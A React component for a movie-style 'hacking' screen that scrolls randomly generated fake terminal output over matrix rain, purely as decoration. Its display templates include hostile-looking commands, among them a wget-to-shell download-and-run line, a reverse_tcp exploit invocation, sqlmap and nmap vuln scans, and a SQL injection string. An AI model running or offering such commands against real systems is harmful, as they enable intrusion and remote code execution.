import { useCallback, useEffect, useRef, useState } from 'react';
import { sfx, unlockAudio } from '../audio';

const HEX = '0123456789ABCDEF';
const rnd = (n) => Math.floor(Math.random() * n);
const hex = (n) => Array.from({ length: n }, () => HEX[rnd(16)]).join('');
const ip = () => `10.13.${rnd(40)}.${rnd(254) + 1}`;
const port = () => [22, 80, 443, 3306, 5432, 8081, 8443, 9001, 9443][rnd(9)];

const TEMPLATES = [
  () => ({ k: 'dim', t: `[${(3000 + rnd(900)).toFixed(3)}] TCP: request_sock_TCP: Possible SYN flooding on port ${port()}` }),
  () => ({ k: 'out', t: `nmap -sS -A -T4 ${ip()}/24 --script vuln` }),
  () => ({ k: 'dim', t: `0x${hex(4)}0  ${hex(8)} ${hex(8)} ${hex(8)} ${hex(8)}  |${hex(4)}....${hex(4)}|` }),
  () => ({ k: 'ok', t: `[+] session opened 10.13.37.42:${port()}  uid=0(root)` }),
  () => ({ k: 'warn', t: `[*] cracking shadow hash  ${hex(16)}  ${rnd(99)}%` }),
  () => ({ k: 'dim', t: `io.netty.channel.nio.NioEventLoop@${hex(6)} - handshake ${rnd(999)}ms` }),
  () => ({ k: 'out', t: `SELECT ${['*', 'user,pass', 'token'].at(rnd(3))} FROM ${['users', 'accounts', 'sessions'].at(rnd(3))} WHERE id='${rnd(99999)}' --` }),
  () => ({ k: 'dim', t: `[kernel] ${hex(4)}:${hex(4)}: PCIe BUS ERROR: severity=corrected, type=Physical Layer` }),
  () => ({ k: 'ok', t: `[+] RSA-4096 keypair generated → /root/.ssh/id_${rnd(9)}` }),
  () => ({ k: 'dim', t: `ssh -o StrictHostKeyChecking=no root@${ip()} -p ${port()}` }),
  () => ({ k: 'out', t: `curl -sk https://${ip()}/api/v2/admin?token=${hex(24)}` }),
  () => ({ k: 'dim', t: `[${(4000 + rnd(900)).toFixed(3)}] eth0: link up, 10Gbps, full-duplex  mtu 9000` }),
  () => ({ k: 'warn', t: `[!] inject payload 0x${hex(6)} → offset ${4096 * (rnd(8) + 1)}` }),
  () => ({ k: 'out', t: `openssl enc -aes-256-cbc -d -in vault.enc -pass pass:${hex(12)}` }),
  () => ({ k: 'dim', t: `netfilter: nf_conntrack: table full, dropping packet` }),
  () => ({ k: 'ok', t: `[+] privilege escalation complete — root shell on 10.13.37.42` }),
  () => ({ k: 'dim', t: `burp: ${['GET', 'POST', 'PUT'].at(rnd(3))} /internal/${['debug', 'health', 'metrics', 'admin'].at(rnd(4))} 200 ${rnd(400)}ms` }),
  () => ({ k: 'out', t: `python3 exploit.py --target ${ip()} --payload reverse_tcp --lhost ${ip()}` }),
  () => ({ k: 'dim', t: `[${(5000 + rnd(900)).toFixed(3)}] EXT4-fs (sda1): recovery complete` }),
  () => ({ k: 'warn', t: `[*] trace detected from ${ip()} — spoofing route ... done` }),
  () => ({ k: 'ok', t: `[+] firewall rule bypassed: ALLOW loopback -> 9443` }),
  () => ({ k: 'dim', t: `cat /proc/${rnd(9000)}/maps | grep rw-p | wc -l → ${rnd(900)}` }),
  () => ({ k: 'out', t: `wget -q -O- http://${ip()}/shell.php?cmd=${hex(8)} | base64 -d | sh` }),
  () => ({ k: 'dim', t: `crypto: RSA decrypt 2048-bit block ........ ${rnd(99)}%` }),
  () => ({ k: 'err', t: `[x] auth fail 10.13.37.42 — retrying with token ${hex(10)}` }),
  () => ({ k: 'ok', t: `[+] dns tunnel established — ${hex(6)}.exfil.${ip()}` }),
  () => ({ k: 'dim', t: `systemd[1]: Started Session ${rnd(999)} of user root.` }),
  () => ({ k: 'out', t: `sqlmap -u "http://${ip()}/login.php?id=1" --batch --dbs` }),
  () => ({ k: 'warn', t: `[*] proxy hop ${rnd(9) + 1}/9 → ${ip()}:${port()}  latency ${rnd(180)}ms` }),
  () => ({ k: 'dim', t: `mmap(0x${hex(8)}, ${4096 * (rnd(64) + 4)}, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON) = 0x${hex(8)}` }),
];

const LABELS = [
  'BYPASSING FIREWALL',
  'DUMPING SHADOW HASHES',
  'SPOOFING MAC ADDRESS',
  'DECRYPTING VAULT',
  'TUNNELING PACKETS',
  'SCRUBBING TRACE',
  'ESCALATING PRIVILEGES',
  'CRACKING RSA KEY',
];

export default function MovieMode({ soundOn }) {
  const [feed, setFeed] = useState([]);
  const [progress, setProgress] = useState(0);
  const [granted, setGranted] = useState(false);
  const [breaches, setBreaches] = useState(0);
  const [label, setLabel] = useState(LABELS[0]);
  const [trace, setTrace] = useState(12);
  const canvasRef = useRef(null);
  const progRef = useRef(0);
  const grantedRef = useRef(false);
  const idleRef = useRef(null);

  // matrix rain
  useEffect(() => {
    const canvas = canvasRef.current;
    if (!canvas) return;
    const ctx = canvas.getContext('2d');
    let raf = 0;
    let cols = [];
    const chars = 'アイウエオカキクケコサシスセソタチツテトナニヌネノ0123456789ABCDEF<>/\\{}[]$#@%&*'.split('');

    const resize = () => {
      const dpr = Math.min(window.devicePixelRatio || 1, 2);
      const w = canvas.clientWidth;
      const h = canvas.clientHeight;
      canvas.width = Math.floor(w * dpr);
      canvas.height = Math.floor(h * dpr);
      ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
      const size = 13;
      const count = Math.ceil(w / size);
      cols = Array.from({ length: count }, () => ({
        y: Math.random() * h,
        speed: 0.6 + Math.random() * 1.8,
        size,
      }));
    };
    resize();
    window.addEventListener('resize', resize);

    let last = 0;
    const draw = (t) => {
      raf = requestAnimationFrame(draw);
      if (t - last < 45) return;
      last = t;
      ctx.fillStyle = 'rgba(5, 8, 7, 0.18)';
      ctx.fillRect(0, 0, canvas.clientWidth, canvas.clientHeight);
      ctx.font = '13px ui-monospace, Menlo, monospace';
      for (let i = 0; i < cols.length; i++) {
        const c = cols[i];
        const ch = chars[Math.floor(Math.random() * chars.length)];
        const x = i * c.size;
        ctx.fillStyle = Math.random() > 0.94 ? 'rgba(0, 229, 255, 0.55)' : 'rgba(0, 255, 136, 0.30)';
        ctx.fillText(ch, x, c.y);
        c.y += c.speed * 3.2;
        if (c.y > canvas.clientHeight + 20) {
          c.y = -Math.random() * 200;
          c.speed = 0.6 + Math.random() * 1.8;
        }
      }
    };
    raf = requestAnimationFrame(draw);
    return () => {
      cancelAnimationFrame(raf);
      window.removeEventListener('resize', resize);
    };
  }, []);

  const pushLines = useCallback((count) => {
    const batch = Array.from({ length: count }, () => TEMPLATES[rnd(TEMPLATES.length)]());
    setFeed((prev) => {
      const next = [...prev, ...batch];
      return next.length > 44 ? next.slice(next.length - 44) : next;
    });
  }, []);

  // idle stream keeps the screen alive
  useEffect(() => {
    idleRef.current = setInterval(() => {
      pushLines(1);
      setTrace((v) => Math.max(3, Math.min(87, v + rnd(9) - 4)));
    }, 420);
    return () => clearInterval(idleRef.current);
  }, [pushLines]);

  const grant = useCallback(() => {
    grantedRef.current = true;
    setGranted(true);
    setBreaches((b) => b + 1);
    if (soundOn) sfx('grant');
    setTimeout(() => {
      grantedRef.current = false;
      progRef.current = 0;
      setProgress(0);
      setGranted(false);
      setLabel(LABELS[rnd(LABELS.length)]);
    }, 3400);
  }, [soundOn]);

  const charge = useCallback(
    (amount) => {
      if (grantedRef.current) return;
      unlockAudio();
      if (soundOn) sfx(Math.random() > 0.72 ? 'ok' : 'tick');
      if (navigator.vibrate) navigator.vibrate(6);
      pushLines(2 + rnd(4));
      progRef.current = Math.min(100, progRef.current + amount + rnd(5));
      setProgress(progRef.current);
      if (progRef.current >= 100) grant();
    },
    [grant, pushLines, soundOn],
  );

  // any key on desktop
  useEffect(() => {
    const onKey = (e) => {
      if (e.metaKey || e.ctrlKey || e.altKey) return;
      if (e.key === 'Escape') return;
      charge(4);
    };
    window.addEventListener('keydown', onKey);
    return () => window.removeEventListener('keydown', onKey);
  }, [charge]);

  // slow auto creep so it never stalls
  useEffect(() => {
    const id = setInterval(() => {
      if (grantedRef.current) return;
      progRef.current = Math.min(99, progRef.current + 0.7);
      setProgress(progRef.current);
      if (progRef.current >= 99.9) grant();
    }, 900);
    return () => clearInterval(id);
  }, [grant]);

  const pct = Math.floor(progress);

  return (
    <div
      className="screen movie-screen"
      onPointerDown={(e) => {
        if (e.target.closest('.movie-header')) return;
        charge(6);
      }}
    >
      <canvas ref={canvasRef} className="matrix" />

      <div className="movie-header">
        <div className="movie-title">
          <span className="live-dot" /> BREACH IN PROGRESS
        </div>
        <div className="movie-sub">
          target 10.13.37.42 · {breaches} breaches · {pct}%
        </div>
      </div>

      <div className="gauge-wrap">
        <div className="gauge">
          <div className="gauge-fill" style={{ width: `${Math.max(2, progress)}%` }} />
        </div>
        <div className="gauge-meta">
          <span>{label}…</span>
          <span className={pct > 80 ? 'warn' : ''}>{pct}%</span>
        </div>
      </div>

      <div className="codefeed" aria-hidden="true">
        {feed.map((l, i) => (
          <div className={`feed-line feed-${l.k}`} key={`${i}-${l.t.slice(0, 8)}`}>
            {l.t}
          </div>
        ))}
      </div>

      <div className="movie-foot">
        <div className="foot-col">
          <span className="foot-k">TRACE</span>
          <span className="foot-v">{trace}%</span>
        </div>
        <div className="foot-col">
          <span className="foot-k">NODE</span>
          <span className="foot-v">kaon-07</span>
        </div>
        <div className="foot-col">
          <span className="foot-k">KERNEL</span>
          <span className="foot-v">6.8.0-ghost</span>
        </div>
      </div>

      {!granted && (
        <div className="tap-hint">
          <span className="tap-ring" />
          화면 아무 곳이나 탭해서 해킹하세요
        </div>
      )}

      {granted && (
        <div className="granted">
          <div className="granted-box">
            <div className="granted-glitch" data-text="ACCESS GRANTED">
              ACCESS GRANTED
            </div>
            <div className="granted-sub">root@10.13.37.42 · traces wiped</div>
            <div className="granted-sub dim">breach #{breaches} complete</div>
          </div>
        </div>
      )}
    </div>
  );
}
